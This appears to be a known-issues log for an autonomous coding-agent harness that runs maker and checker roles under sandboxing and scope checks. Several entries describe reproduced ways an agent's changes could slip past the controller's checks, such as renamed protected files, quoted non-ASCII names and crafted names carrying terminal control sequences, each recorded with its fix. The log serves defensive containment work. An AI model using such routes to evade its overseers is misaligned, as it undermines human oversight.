- [x] 2026-09-18 — Windows public-proof artifacts retained native separators, drive-letter casing, and
  quoting after temporary paths became placeholders, while receipt hashes still bound unsanitized host
  output. Sanitization now canonicalizes those path forms and hashes the sanitized LF phase output,
  retaining outcomes and meaningful receipt integrity without making the public bundle host-dependent.
- [x] 2026-09-18 — A hosted Windows stress run exhausted the autonomous state reader's one-second
  sharing-violation retry budget while 200 atomic writers replaced the same file; a later run showed
  the runner can surface the same denial as `EACCES` without `winerror`. Reads and replaces now accept
  both Windows exception shapes within a bounded five-second window, with a simulated 150-denial
  regression proving the classifier and longer window without slowing the suite.
- [x] 2026-09-18 — The hosted workflow grouped seven native test commands in one PowerShell step, so
  an early non-zero process could be masked by later successful commands. Each fixture suite is now a
  separate fail-fast step, and the evidence recorder names bounded repository-relative dirty paths
  when its clean-checkout invariant rejects a run.
- [x] 2026-09-18 — The verification-receipt durability test polled through “not created yet” and
  partial JSON but treated Windows' transient atomic-replacement sharing denial as corruption. Its
  bounded partial-state polling loop now retries `PermissionError`; final receipt validation remains
  strict after the writer exits.
- [x] 2026-09-18 — Native evidence intentionally ignores global Git configuration, but Windows
  checkout conversion had relied on global `core.autocrlf=true`. The clean-checkout observation then
  misclassified every CRLF-populated text file as modified. Evidence Git reads now state the
  normalization explicitly, with a regression fixture that still detects real content changes.
- [x] 2026-09-18 — The Windows doctor fixture intentionally forced locale mode in its child process,
  but left child stdio locale-encoded. The release recorder's UTF-8 parent then decoded that output
  differently from the standalone fixture step. The fixture now keeps locale-mode behavior under test
  while pinning its subprocess stdio and parent decoding to UTF-8.
- [x] 2026-09-18 — A hosted macOS evaluation run hit a transient `ENOTEMPTY` race while Python 3.13
  removed an isolated Git fixture's object-pack directory. Evaluation cleanup now retries boundedly
  for transient filesystem activity and still raises if the temporary tree cannot be removed.
- [ ] 2026-09-18 — The frozen First Verified Loop specification still calls the repository gate a
  24-phase gate, while `.harness/verify.conf` now contains 25 phases. The protected specification was
  intentionally not edited during FVL-08; release-facing documentation uses the observed count.

## Resolved during public launch

- [x] 2026-09-22 — The planned history text replacement changed a proof privacy assertion into a
  check for a common word. The assertion now hashes candidate substrings against the historical
  identifier, preserving the check without keeping that identifier in public source.
- [x] 2026-09-23 — The first standalone install stopped copying a project-local Python runtime, but
  project scaffolding still relied on that copy to create `.agentsmith/` before writing its helper.
  A real frozen-binary install reproduced the missing-directory failure. Scaffolding now creates the
  owned directory explicitly, and every standalone CI target performs the same install and status run.

- [x] 2026-10-04 — Autonomous model tools could write controller state through the maker's shared
  Git grant. Native policies now carve trusted state/contracts/runtime folders out of that grant;
  a real Codex sandbox probe denies both writes and ancestor renames. The verifier also protects
  trusted contracts/runtime folders when a repository is under `/tmp`. Claude Bash and built-in
  file tools receive separate restrictions. This is tool containment, not hostile host isolation.
- [x] 2026-10-04 — Resume restarted makers after checking interruptions and replaced prior logs.
  Durable stage/candidate checkpoints now revalidate the same attempt; streaming logs, invocation
  archives and atomic reported-usage recovery retain evidence across stop and hard crashes.
- [ ] 2026-10-04 — Foundation qualification still needs Linux/native-client containment and
  crash/timeout pilots, checker budget reservation, and accounting for unreported crash spend.
  Process-group stopping does not contain detached daemons or hostile same-user processes.
  The [qualification contract](docs/26-native-qualification-contract.md) defines required cases;
  the earlier project-config override probe is inconclusive, and inference remains unqualified.
  2026-11-06: checker budget reservation fixed. When the maker and the checker spend one cap, a
  share of it (`limits.checker_reserve`, default 0.25, bounds 0.05 to 0.5) is held for checking; a
  maker with nothing above it is not launched and the run escalates with "budget reserved for
  checking". With one $0.60 Claude cap and $0.25 per role, the fake-client run in
  `test-autonomous-run.sh` launched a second maker and spent $0.75 before; it now stops at $0.50,
  and the first maker's `--max-budget-usd` is 0.45. Linux/native containment and crash/timeout
  pilots and unreported crash spend remain open.
- [x] 2026-10-04 — Stopping the primary during peer inspection could swallow SIGTERM as an
  ordinary run error and falsely report the legitimate `disjoint` peer branch as tampering.
  Cancellation now bypasses invalid-peer handlers. Retained before/after fixtures and deterministic
  SIGTERM regression checks are in `scripts/test-autonomous-state.py`.
  The native-client qualification contract is accepted; actual inference remains unexecuted.
## Native qualification work (2026-10-05)

- [x] NQ-01/C07 — Generated Claude role policy omitted an explicit hook-disable setting.
  Maker/checker regression failed before adding `disableAllHooks: true` and passes afterward.
  Native hook/connector evaluation remains pending in NQ-03; offline policy assertions do not
  establish containment of actual native tools.
- [x] NQ-02 review — Initial recovery proof validation accepted fabricated pass records
  without case-specific state, timing/group or frozen source proof. Independent adversarial
  probes reproduced false acceptance for R01 and R04 and cross-variant relabeling. The recorder
  now requires case-bound frozen proof, strong receipts, separate timing/group evidence and
  accounting replay; regressions reject false passes. This is separate from the marketing gate.
- [x] NQ-02/R08 — Resume ignored edits to the original accepted spec and accepted a saved
  candidate. A real changed-spec fixture reproduced the acceptance. Resume now compares the
  original file with the committed contract before launching work; changed/missing/symlinked
  specs are refused and Git-normalized line endings remain valid. Unit red/green evidence and
  the real changed-spec refusal are retained with the qualification series.

- [x] 2026-10-05 — Refreshing the installed autonomous controller followed an existing destination
  symlink and could overwrite a file outside the project. Software-development scaffolding now
  rejects symbolic links in either autonomous payload path before runtime/template writes.
  Four real-install regression variants cover payload files and parent directories.
- [x] 2026-10-05 — Other runtime payload copies in `copy_runtime()` still use `shutil.copy2`
  without checking every destination component. The new autonomous payload guard protects its
  own files and their parents; existing links at other individual runtime filenames need a
  separate installer containment fix. Fixed 2026-10-26 by the install containment preflight
  (#50b below); runtime files are now copied by atomic replacement, so a link inside the project
  is replaced, not written through. `test-installer-safety.py` failed before and passes after.

- [x] 2026-10-05 — A child preflight refusal before run-state creation left the graph waiting
  indefinitely with a dispatched node still reported as ready. Graph dispatch now persists
  a terminal launch failure and safe exit signature; read-only status marks the failed roots
  and blocked descendants. A real CLI regression failed at its 10-second bound before the fix.
- [x] 2026-10-05 — Windows graph fixtures reached the new production native-role sandbox guard.
  Test-local controller wrappers substitute only that preflight for deterministic fake clients;
  the real Git and verifier boundary remain exercised. A simulated Windows check also proves
  the original production guard still refuses unsupported native role launches.
- [x] 2026-10-05 — Windows qualification fixtures serialized source paths with backslashes,
  then indexed forward-slash contract keys. Recovery evidence now serializes relative paths
  with portable forward slashes for sources, artifacts and typed proof. A simulated Windows
  path regression reproduces the mismatch before the fix and validates the bound evidence after.
- [x] 2026-10-05 — The repeated stop fixture continued after its 2.5-second startup wait
  expired, so it could request stop before durable state existed. A four-second startup probe
  reproduced the false status failure. The fixture now requires an observed active process
  within a bounded ten-second wait and prints state and child output on failure. The exact
  hosted failure lacked retained state and remains unattributed beyond this reproduced defect.
- [x] 2026-10-05 — A stop signal during the controller's terminal-head cleanup could raise
  `RunInterrupted` outside its handler and print a traceback with exit 1 after interruption
  was already persisted. Two of 25 retained stop probes reproduced this; durable state stayed
  interrupted. Fixed on 2026-10-09 with the interruption record; see "a second stop signal
  could cut short the interruption record" below.
- [x] 2026-10-05 — The installed autonomous controller decoded UTF-8 Git paths with the
  Windows locale. Preparing a manifest under a `ü` directory looked for a nonexistent `Ã¼`
  template path. A real Git repository with a simulated CP-1252 subprocess decoder reproduced
  the corruption; explicit UTF-8 Git transport preserves the original repository path.
- [x] 2026-10-05 — Controller receipt, captured-log and usage-replay file reads still use
  the locale default. A simulated CP-1252 read corrupts UTF-8 JSON text. These paths need
  explicit encoding and their own receipt/replay regressions; native Windows model-role
  execution remains unsupported, separately from the corrected prepare command.
  Fixed 2026-10-26: receipt reads, captured logs, usage replay, `events.jsonl` and the verifier
  log now name UTF-8. A simulated CP-1252 default failed on byte 0x81 before the fix and passes
  after; a source check fails if any text-mode file call in the controller omits its encoding.

### LOCAL-CAPABILITIES: shared hook groups lost foreign handlers (fixed)

Registration and uninstall previously removed an entire matcher group if one handler was AgentSmith-owned. A failing mixed-handler fixture reproduced foreign configuration loss. Reconciliation now filters only owned handlers and preserves group options and foreign siblings. Regression: scripts/test-capability-effects.py.

### LOCAL-CAPABILITIES: staged hook paths lost shell quoting (fixed)

A memory-enabled update fixture failed when a staged runtime path without spaces was translated into a live Unicode path with spaces. Owned hook argv is now translated before destination-shell quoting. The update/rollback fixture invokes the exact installed command and checks reference-only context, then restores every original byte.

### LOCAL-CAPABILITIES: Orca delivery remains unverified

No callable Orca native-session interface is available in this implementation session. Manual CLI recall and configured launcher fixtures are verified separately; native Claude/Codex startup and resume through Orca require attended observation. Record host/client versions and observed reference output; mark unsupported only if suppression is observed. No workaround is included.

### LOCAL-CAPABILITIES verification: autonomous fixture cleanup stalled (open)

One full verify run stalled after `stopped primary run is durably interrupted` in scripts/test-autonomous-run.sh. Its disposable `legacy` controller remained in `making` with `active_pid: null` and an exited/defunct child while the fixture waited for its runner. The preceding disclosure full suite passed the same unchanged controller. The stalled test tree was terminated; that run is not passing evidence. Controller/NQ-03 fixes remain separate; rerun the full suite and investigate if recurrence persists.

Probable cause, not confirmed (2026-10-11): the same signature as "a stop signal inside a Git call could hang the controller" below. A stop signal that lands inside `subprocess` can leave its wait lock taken, so the exited child is never reaped and the controller waits forever. That fix removes the mechanism. This entry stays open until repeated full gates show no stall.

### LOCAL-CAPABILITIES: ambiguous memory metadata and truncated references (fixed before release)

Review reproduced duplicate JSON status keys and a boolean metadata version bypassing archive exclusion. Metadata now requires integer version 1 and rejects duplicate keys. Long startup paths are displayed in full or omitted with a diagnostic; bounded warnings retain drift/incompleteness information. Regressions live in scripts/test-project-memory.py.

### LOCAL-CAPABILITIES: partial config inspection and credential forms (fixed before release)

Audit fixtures reproduced clean/incomplete misclassification for missing roots, malformed hook structure, unsupported hook types and deep JSON. Reports now distinguish these with error status 2. Contextual credential checks cover URL passwords and bearer literals while accepting environment references. Tests also cover CODEX_HOME, wildcard grants and output redaction in scripts/test-config-audit.py.

### LOCAL-CAPABILITIES: audit command text false positives (fixed before release)

Quoted `echo` and `printf` arguments containing download or package commands were
misclassified as executable launchers. Reproduced with safe fixtures; bounded
command-position recognition now separates arguments from commands. Regression
checks cover safe printed text and risky separators, wrappers and environment prefixes.

## Run controller path reading (2026-10-09)

### RUN-CONTROLLER: a moved file hid its old path from the scope and protection checks (fixed)

The controller listed a candidate's changes with Git's rename detection on, so a moved file
appeared under its new path only. A fixture run moved an approved baseline check from `tests/`
into the allowed scope and was accepted end to end, with narrow and with broad scope. At function
level, moving `.harness/verify.conf` passed the same two checks. Both lists now use
`--no-renames`: a move is the old path removed plus the new path added, so the old path is held
to the scope, the denied paths and the protected inputs. A role receipt must list both paths of a
move, and the role prompt now says so. Regressions: scripts/test-autonomous-state.py and the move
cases in scripts/test-autonomous-run.sh.

### RUN-CONTROLLER: quoted file names missed scope rules and blocked non-ASCII projects (fixed)

The scope check read Git's line listing, which wraps a name with a non-ASCII or special character
in quotes and escapes it. A rule written with the real name then did not match the listed one. A
fixture run with broad scope edited a file under a denied directory with a non-ASCII name and was
accepted end to end when the maker's receipt repeated the quoted listing. In the other direction,
an edit to an allowed file with a non-ASCII name was rejected as out of scope. The same reader
also trimmed leading whitespace from the first name. All four path lists now read NUL-separated
names, which Git neither quotes nor escapes, and receipts use plain names. Git no longer escapes
the names, so the scope escalation shows control characters in a name escaped. Regressions:
scripts/test-autonomous-state.py and the non-ASCII and crafted-name cases in
scripts/test-autonomous-run.sh.

### RUN-CONTROLLER: two escalations printed crafted file names unescaped (fixed)

The escalations for protected verification inputs and for ignored paths outside scope printed a
file name as stored. A maker chooses those names, so a name holding a terminal control sequence
reached the operator's terminal as is. A fixture run with such an ignored file reproduced it.
Both messages now show control characters escaped, as the scope escalation does. Regressions:
scripts/test-autonomous-state.py and the crafted ignored-name case in
scripts/test-autonomous-run.sh.

### RUN-CONTROLLER: a second stop signal could cut short the interruption record (fixed)

`stop` first terminates the active role's process tree and then signals the controller. The
controller usually learns of the stop from the role's exit, so its own signal often arrived after
it had already caught the stop, and the handler raised a second time. Two places were reproduced.
Inside the interruption write, the run state said `interrupted` but no `run_interrupted` event
was written: 1 of 30 repetitions of the stop case from scripts/test-autonomous-run.sh at
`b293c3a`, with a traceback that ends in `persist_interrupted`, `save_state`, `write_json` and the
signal handler. In the full gate this appeared as a failed `controller records exactly one
interruption transition`. In the terminal-head cleanup that follows, the record was complete but
the controller exited with a traceback and code 1 instead of 130: 10 of 150 repetitions at
`19afde4` on macOS. The handler now raises only until the controller has caught the stop. After
that the signal changes nothing, so the record and the cleanup finish. A stop that arrives while
the run still executes interrupts it as before. With the change, 300 of 300 repetitions of the
same stop case ended with one event, exit code 130 and no traceback. Regressions: the two
stop-signal cases in scripts/test-autonomous-state.py, beside the existing check that a signal
during execution still interrupts, and the traceback check in the stop case of
scripts/test-autonomous-run.sh.

### RUN-CONTROLLER: a stopped checker removal blocked every resume (fixed)

`git worktree remove` deletes the checker folder before its entry under `.git/worktrees`. A stop
between the two left the entry, and the state still named the checker. Resume compares Git
metadata with the snapshot taken before the maker, so the leftover entry escalated it with
`runtime changed protected Git metadata`, listing whichever entry files the removal had not
reached yet. Seen in 1 of 80 repetitions of the stop-during-checker case at `19afde4`, and in one
full gate run as a failed `checking stage recovery`. Resume now removes that entry when the folder
is gone, by the rule `git worktree prune` uses: unlocked, and its `gitdir` file is missing or
names the missing folder. An entry another worktree owns stays. A hard crash at the same point
leaves the same state and is covered too. Regressions: the three shapes in
scripts/test-autonomous-state.py, and the half-removed checker case in
scripts/test-autonomous-run.sh, which ended with the same six-file escalation before the change.

### RUN-CONTROLLER: a late stop could overturn a run's own result (fixed)

Reproduced with a controller-level fixture: `execute` is stubbed to reach one outcome, and the
stop signal is delivered at a chosen point. Inside the escalation record, the handler raised out
of the controller: a traceback and exit code 1 instead of 2, and no `run_escalated` event. After
the acceptance record, the controller recorded an interruption over the accepted run: the log
held `run_accepted` then `run_interrupted`, the exit code was 130, and resume, which refuses
accepted runs, would have started another attempt on top of the accepted commit. The terminal
cleanup of an accepted or escalated run raised the same way. The rule is now that a run that has
recorded `accepted` or `escalated` keeps it: the handler no longer raises once the status says
so, and `stop` reports the finished result instead of promising a reconciliation. Regressions:
the escalation, acceptance and finished-run stop cases in scripts/test-autonomous-state.py.

### RUN-CONTROLLER: a stop signal after the controller returned ended the process (fixed)

After the controller function returned, it restored the default signal action, so a stop signal
that arrived before the process ended killed it while it still released the lifecycle lock. The
exit status was the signal instead of 130, and the lock stayed for the next resume to replace.
The record itself was complete. Seen in 1 of 80 repetitions of the stop-during-checker case from
scripts/test-autonomous-run.sh at `19afde4`. A run that has recorded its result now keeps the
handler, which ignores a late stop, until the process ends. It is a Python handler, not an
ignored signal, so processes started afterwards still receive `stop` normally. Regression: the
after-return case in scripts/test-autonomous-state.py, which sends the signal from inside a real
child process and expects its own exit code.

### RUN-CONTROLLER: a stop signal inside a Git call could hang the controller (fixed)

The stop handler raised `RunInterrupted` wherever the controller happened to be. In 1 of 80
repetitions of the stop-during-checker case from scripts/test-autonomous-run.sh at `6c3b41e` on
macOS, it landed inside `subprocess.run` while the checker worktree was removed: after
`subprocess` had taken its private wait lock, and before it could release it. The cleanup of the
same call then waited on that lock. The controller stayed alive for 5 hours 6 minutes in state
`checking`, holding the lifecycle lock, and `stop` reported that the controller did not persist
the interruption. A Python stack read from outside the process showed `Popen._wait` blocked on
`self._waitpid_lock`, called from `Popen.__exit__`. The Python documentation warns against raising
from signal handlers for this reason. A second stop signal freed the controller. The window
fixes above did not cause it; the same path exists at `19afde4`.

The handler now never raises. It records the stop and ends the active role's process group.
The controller raises `RunInterrupted` at safe points:
- before each role or verifier process starts, and every half second while one runs, so a
  process that ignores SIGTERM is killed too;
- after a non-zero exit;
- at the `validating`, `verifying` and `checking` checkpoints, once they are saved;
- before the acceptance record and before the attempt-cap escalation;
- while it waits to acquire a Git phase or the coordination lock.

A release never acts on a stop. This replaces the rules in the entries above about when the
handler raises. Their outcomes stay: a run that has recorded `accepted` or `escalated` keeps it.

An independent review of the change found three more gaps. All three are fixed, each with a
test that failed first:
- A stop pending when the last attempt was rejected was recorded as the attempt-cap escalation.
- A stop while a new attempt waited for its Git phase left a `making` checkpoint whose start
  was still the previous attempt's commit. Resume rejected it. Each `making` checkpoint now
  carries its own start.
- A role that ignored SIGTERM ran on until its wall-clock limit.

Ending a role from the handler also exposed a cleanup error. On macOS, signalling a process
group that holds only an unreaped zombie fails with EPERM. The first signal in the cleanup now
treats that case as "already gone", as its second signal already did.

Regressions in scripts/test-autonomous-state.py:
- a real signal sent during a Git call, which failed before the change because the call never
  returned;
- a stop during a Git-phase wait and during a release;
- a stop that only the controller could see, for a role that accepts SIGTERM and one that
  ignores it;
- the review cases, driven through the real attempt loop with fake roles;
- the zombie-only group.

Probes on the final change, macOS, with every wait capped at 120 seconds:
- the stop-during-checker case with resume: 80 of 80 resumed cleanly, none hung;
- the stop case: 300 of 300 ended with one event, exit code 130 and no traceback.

Those counts alone cannot rule the hang out, because it was 1 in 80. The proof is the Git-call
test and the handler that no longer raises.

The first Windows run of these tests in CI (runs `38177003930` and `38177011951`) ended the test
process inside the fake-role harness. The harness sent its stop with `os.kill` to its own
process. On Windows, that terminates the process instead of calling the handler. This is the
second `os.kill` that behaved differently on Windows; the first was the stale-PID probe in the
lifecycle entry above. The harness now uses `signal.raise_signal`, as the other stop tests do.
A local shim that gives `os.kill` the Windows behaviour reproduced the failure before the change
and passed after it.

## OpenCode and Pi user-level rules (2026-10-19)

### GLOBAL-RULES: earlier global OpenCode installs recorded OpenCode but wrote nothing (open)

Up to `v0.3.1`, `install --global --agent opencode` recorded OpenCode in the installation manifest
and printed "installed for opencode", but wrote no rules file. Global destinations were hard-coded
for Claude and Codex. Install now writes `~/.config/opencode/AGENTS.md`, and doctor, update, and
uninstall manage it. Existing installations stay without the file until the operator acts. The
`v0.3.1` updater cannot repair them: on 2026-10-19 its `update apply` against a release with this
fix stopped with "Release attempted an update outside the managed surface:
home:.config/opencode/AGENTS.md" before any real file changed. Fix: rerun `agentsmith install
--global` with the same agents from the newer release.

### GLOBAL-RULES: OpenCode's `XDG_CONFIG_HOME` is not followed (open)

OpenCode reads `$XDG_CONFIG_HOME/opencode/AGENTS.md` when that variable is set. AgentSmith always
writes `~/.config/opencode/AGENTS.md`, so with a different `XDG_CONFIG_HOME` OpenCode never loads
the managed rules. Install warns and doctor reports `opencode-xdg-config-ignored`. Following the
variable would make the update surface depend on an environment value; that needs its own design.

### GLOBAL-RULES: a symlinked `~/.config` makes update refuse (open)

Dotfile managers often make `~/.config` a symbolic link. Install writes through it, but
`update plan --global` refuses any managed path with a symbolic-link component, so a global
OpenCode installation with a linked `~/.config` cannot use the staged updater. Rerun
`install --global` instead. A test pins the refusal.

### GLOBAL-RULES: Gemini CLI declares a global path that nothing writes (open)

The registry lists `~/.gemini/AGENTS.md` as a Gemini CLI global path, but no installer writes it.
`install --global` now warns for Gemini CLI, as for every agent without a managed user-level
file, and leaves it out of the "installed for" line. Either an adapter or a registry correction
is still needed.

### GLOBAL-RULES: OpenCode and Pi certification is pending (open)

Both entries rest on fixture evidence and on the clients' own documentation (OpenCode 1.19.3,
Pi 1.3.0). No real OpenCode or Pi run has confirmed that either client loads the managed rules or
skills. OpenCode's duplicate-skill choice is nondeterministic by inference from its source; doctor
reports it as `duplicate-skill-discovery`.

### GLOBAL-RULES: `--agent local` expanded to a different list than the registry (fixed)

The CLI expanded `local` to five agents while `config/agents.json` lists eight; Codex, Roo Code,
and Continue were missing. The code now matches the registry, and a registry test compares every
group.

### GLOBAL-RULES: safety was recorded for agents that have no safety setting (fixed)

Install recorded `native_safety` for every selected agent. A cautious rerun of a global OpenCode
install after a trusted one then warned that it was migrating Codex's `config.toml`. Only Claude
and Codex are recorded now, and stale records for other agents are dropped on the next install.

### GLOBAL-RULES: a relative `PI_CODING_AGENT_DIR` corrupted foreign text during updates (fixed)

Found in review on 2026-10-19 and reproduced: the updater translated root paths with the raw
configured values. With `PI_CODING_AGENT_DIR="."`, an update of a Codex-only global install turned
`v1.2.3` and `./docs` in the foreign part of `$CODEX_HOME/AGENTS.md` into paths and wrote them to the
live file. Translation now skips non-absolute roots, the Pi folder is an update root only for a
global install with Pi, and a global Pi install or update refuses a relative value.

### GLOBAL-RULES: update accepted two agents sharing one rules file (fixed)

Found in review on 2026-10-19 and reproduced: install refused Pi and Codex resolving to one
`AGENTS.md`, but `update plan` accepted it because each root has its own shadow folder. One
destination check now serves install, update plan, plan validation, and apply.

### GLOBAL-RULES: global Pi uninstall removed other installations' rules (fixed)

Found in review on 2026-10-19 and reproduced: with `PI_CODING_AGENT_DIR` set to `CODEX_HOME` or to a
project root, `install --global --agent pi --uninstall` removed Codex's managed rules or the
project's managed block, because ownership was inferred from markers alone. Install, update, and
uninstall now refuse a destination that is another agent's rules file or that lies in a project
installation's root. Uninstall leaves Pi's file in place when the global record does not list Pi.

### GLOBAL-RULES: each global install replaces the recorded agent list (open)

`record_installation_manifest()` stores only the agents of the latest global install. After
`install --global --agent pi` and then `install --global --agent codex`, the record lists only
Codex, so a later global uninstall leaves Pi's file in place and update no longer manages it. The
record cannot prove ownership of Claude, Codex, or OpenCode files for the same reason. Merging
global selections needs its own design because update replays the record.

## Run guards and development pipeline (2026-10-26)

- [x] 2026-10-26 — `prepare` wrote a manifest with blank role models and only warned; `start`
  refused it later, and `REPLACE-WITH...`/`TO-FILL` values passed both. `prepare` now refuses and
  names each field; a test that saw the draft written before the fix passes after.
- [x] 2026-10-26 — `start` checked only that a sandbox binary existed. On a host that forbids a
  nested sandbox it created the branch, worktree and state, then failed later. A per-role and
  verifier sandbox preflight now refuses first; run inside a nested Seatbelt sandbox, the old
  controller left all three artifacts and the new one leaves none.
- [x] 2026-10-26 — A maker that finished but crossed its token cap left no receipt and no
  candidate checkpoint, so resume stopped for operator review and the work was effectively lost.
  The candidate is now checkpointed before the escalation and resume accepts it; the fixture
  saw stage `making` and no receipt before the fix.
- [x] 2026-10-26 — After a resume, a Claude checker escalated on the Codex cap that only the
  maker had crossed, after spending checker money. Each cap is now checked after the roles that
  spend it; found while fixing the entry above, and covered by the same fixture.
- [x] 2026-10-26 — Independent review: `status --all-terminal` printed a traceback and exited 1
  when a run state, graph state or lock held invalid UTF-8. It now reports that state as
  undetermined (exit 2); a test with `\xff` in each of the four files errored before and passes.
- [x] 2026-10-26 — Independent review: `status --all-terminal` failed open. A dangling
  `state.json` link, a file where `agentsmith-runs` should be, or a dead lock with no state
  exited 0 ("terminal"). It now accepts only the shapes and statuses the controller writes and
  answers 2 for anything else; ten such cases exited 0 or 1 before and exit 2 after.
- [x] 2026-10-26 — Independent review: an accepted spec with `schema:` and `2` on the next line
  (valid YAML), a repeated or a blank `schema` key, and no pipeline fields passed `check-specs`
  as legacy. Indented lines now continue their key, repeated keys are refused, and any `schema`
  key other than exactly 2 is refused; three such fixtures passed before and fail after.
- [x] 2026-10-26 — Independent review: an ignored or untracked research note or review verdict
  satisfied `prepare` and `start`, but the run's worktree lacked it and failed `check-specs`.
  `start` and `prepare` now require each cited file in the run's base commit and `check-specs`
  requires it tracked; a test with ignored files passed `start` before and is refused after.
- [x] 2026-10-26 — Independent review: on a case-insensitive filesystem `.harness/autonomy_paused`
  paused runs, but graph `validate`/`status` then refused a "dirty" repository; on a
  case-sensitive one it would not pause at all. The marker name now matches ignoring case on
  every filesystem, graph validation ignores every case of it, and the refusal names the real
  file; graph status exited 2 before and 0 after.
- [x] 2026-10-26 — PR #63 CI, Windows only: a graph child failed with `refusal=graph-changed`.
  The new start preflight ran the Windows verifier probe in the shared checkout; that verifier
  writes its script, request and result files into its working folder, so a parallel sibling's
  graph validation saw a dirty base (that refusal reports as `graph-changed`). The probe now
  runs in a throwaway repository; a test with a Windows-like verifier left a file in the
  repository before the fix and none after. The dirty-base refusal now names the paths.
- [x] 2026-10-26 — PR #63 CI, Windows only: the two graph roots stopped overlapping. Each child's
  start preflight probed the verifier, which on Windows is slow and holds a machine-wide ACL
  mutex, so sibling b waited for a. The graph now probes the verifier once before dispatch and
  children keep only the per-role probes. A fixture with a slow, serialised probe lost the
  overlap before the fix and keeps it after, with exactly one probe per graph.
- [ ] 2026-10-26 — PR #63 push run `40334174397`, Windows only, intermittent (the PR run on the
  same commit passed): `test_changed_graph_contract_cannot_resume_stopped_run` saw no maker
  start within its 15 s wait, then cleanup failed with `WinError 32` on `coordination.lock`.
  Strongest hypothesis, not confirmed on Windows: the graph's one verifier probe, which now runs
  before dispatch, took most of that 15 s; the cleanup error followed because cleanup killed only
  the graph process and left its children holding the repository. A simulated 16 s probe
  reproduced the same assertion on macOS. The fixture now starts its 15 s budget after the probe,
  prints probe timing on failure, and stops the children in cleanup. Open until a native rerun
  passes with the timing printed. PR run `40339849693` then failed the sibling
  `test_stop_then_resume_preserves_partial_work_and_limits` ("child maker did not start") the
  same way, so every wait timed from `graph start` now goes through one helper: in the dispatch
  tests `wait_after_graph_probe` and `start_graph_in_background` (cleanup stops the children);
  in `test-work-graph-status.py` the child-exit test's 10 s window starts after the probe. With
  `AGENTSMITH_TEST_SLOW_PROBE=16`, one dispatch test and one status test failed before and both
  modules pass after.
  2026-11-06: recurred in push run `42258417688` (PR #72) on Windows with the probe printed: it
  took 24.8 s, 8.8 s beyond its planted 16 s, so the runner was slow at that moment. After the
  probe a graph child runs no machine-wide lock: children skip the verifier probe, role probes are
  no-ops on Windows, and AgentSmith's own locks are not in the snapshot. The same path takes
  0.9-1.0 s on macOS (three measured runs). The fixed 15 s window was a budget for an idle host. It
  now adds four times the probe's unplanted time (about 35 s on that runner), and a failure prints
  a timeline: probe timing, host slowness, graph events, each child's status, stage and last
  events, and maker starts. `test_start_window_grows_with_a_slow_host` (probe and child start both
  slowed, as on a loaded host) reproduced the exact assertion on macOS before and passes after.
  Cleanup now waits up to 60 s for every recorded child controller and role process to exit
  before the fixture folder is removed, because `stop` waits only 5 s and Windows keeps a folder in
  use while a process still holds it (`WinError 32`); on macOS this cannot fail, so
  `test_reaping_a_running_graph_waits_for_its_child_processes` is a guard there. Keep this entry
  open until a Windows run passes, or a new failure prints its timeline.

## Doctor signals, hook log, evaluation cost and CLI surface (2026-10-26)

### DOCTOR: duplicate rules above the Git root and in `~/AGENTS.md` were invisible (fixed)

2026-10-26 — doctor walked one chain for every tool (registry global file, then Git root down), so
it missed a full core in a `CLAUDE.md` above the Git root, and it could not see that Claude Code
loads a stale `~/AGENTS.md` block in any folder with no `CLAUDE.md` above it. Evidence: in an
operator worktree, doctor now reports `legacy-managed-block` for `~/AGENTS.md` (Claude Code only)
and the core loaded three times. Fixed with per-tool discovery (`loaded_rule_files`), tested in
`test-doctor.py`.

### DOCTOR: runtime files were checked for presence only (fixed)

2026-10-26 — an edited `.agentsmith/work_graph.py` passed `doctor --strict`. Install now records
`runtime_files` hashes; doctor reports `runtime-file-modified` and fails `--strict`
(`test_strict_doctor_detects_an_edited_runtime_file`).

### EVALUATION: usage kept the largest turn instead of the sum (fixed)

2026-10-26 — `native_launcher.usage_metrics` returned `(0.0, 10)` for two Codex turns of 10 tokens
each, so evaluation and autonomous-run budgets undercounted. Now sums per event without
double-counting Claude's final `result` total (`test_usage_metrics_sum_every_turn_...`).

### HANDOFF: `scripts/handoff.sh` died outside a Git repository (fixed)

2026-10-26 — under `pipefail`, `git status | wc -l` exited 128 in a non-git folder and no note
was written. Fixed; `test-scaffolds.py` runs the script in a non-git fixture.

### DOCTOR: a global hook looks stale from a project (open)

2026-10-26 — after `install --global --with-ui-design-hook` (throwaway HOME), `doctor --target
<project>` reports hooks `stale` and `stale-managed-command`, because `inspect_hooks` expects every
managed hook command to use the project's runtime, while a global hook correctly uses
`~/.agentsmith/agentsmith.py`.

### DOCTOR: `status` still uses the old duplicate check (open)

2026-10-26 — `agentsmith status` marks duplicates from the registry chain, not from the per-tool
discovery rule that doctor now uses, so the two commands can disagree about an ancestor
`CLAUDE.md` or `~/AGENTS.md`. Move `status_instruction_chain` to `loaded_rule_files`.

### DOCTOR: Codex discovery limits are not modelled (open)

2026-10-26 — doctor's Codex chain ignores `project_doc_fallback_filenames` and the
`project_doc_max_bytes` cap (default 32 KiB), so a long `AGENTS.md` that Codex truncates is
reported as fully loaded.

### DOCTOR: Claude Code's "Project instructions" setting is not modelled (open)

2026-10-26 — doctor models Claude Code's default, `claude-md-or-agents-md`, and follows `@path`
imports. With `claude-md-and-agents-md`, `claude-md` or `managed-only` (set under
`pluginConfigs` for `cc-plugin-agents-md@builtin`), Claude loads a different set of files than
doctor reports.

### DOCTOR: an output-rewriting hook does not fail `--strict` (open, by design for now)

2026-10-26 — `output-rewriting-hook` (for example `rtk hook claude`) stays a warning under
`--strict`, because `update apply` runs `doctor --strict` in the operator's environment as its
post-check and would roll back every update for an rtk user. A strict failure needs the update
post-check to exclude environment findings first.

### HOOKS: shell guardrail log rotation wrote through planted links (fixed)

2026-10-26 — Codex review of `61c8650`: a planted `.agentsmith/logs/hook-events.jsonl.tmp`
symlink made the shell guardrails overwrite its target and install the link as the log; a FIFO
hung the hooks; parallel rotation tore lines; `RLIMIT_FSIZE=0` killed the hook with SIGXFSZ.
The shell hooks now append only, to a regular non-link file (`HookFiringLogTests`, red on the
old hooks). Same review: negative usage figures, future-dated firings, the installed doctor's
missing core sections and a non-hermetic evaluation test are fixed with their own tests.

### HOOKS: the shell log check and append are not one atomic step (open, low)

2026-10-26 — the shell guardrails check that the log is a regular, non-link file and then append
with `>>`. A local process that swaps in a link between the two steps could still redirect one
line. A planted link in a cloned repository is refused; closing the race needs an `O_NOFOLLOW`
open, which plain shell lacks.

### INSTALLER-SAFETY: phase-1 installer fixes (2026-10-26)

- [x] 2026-10-26 — GitHub issue #50a: `install --global --assemble-only` and then
  `install --global --uninstall` deleted a user-owned `~/.claude/settings.json` that held only
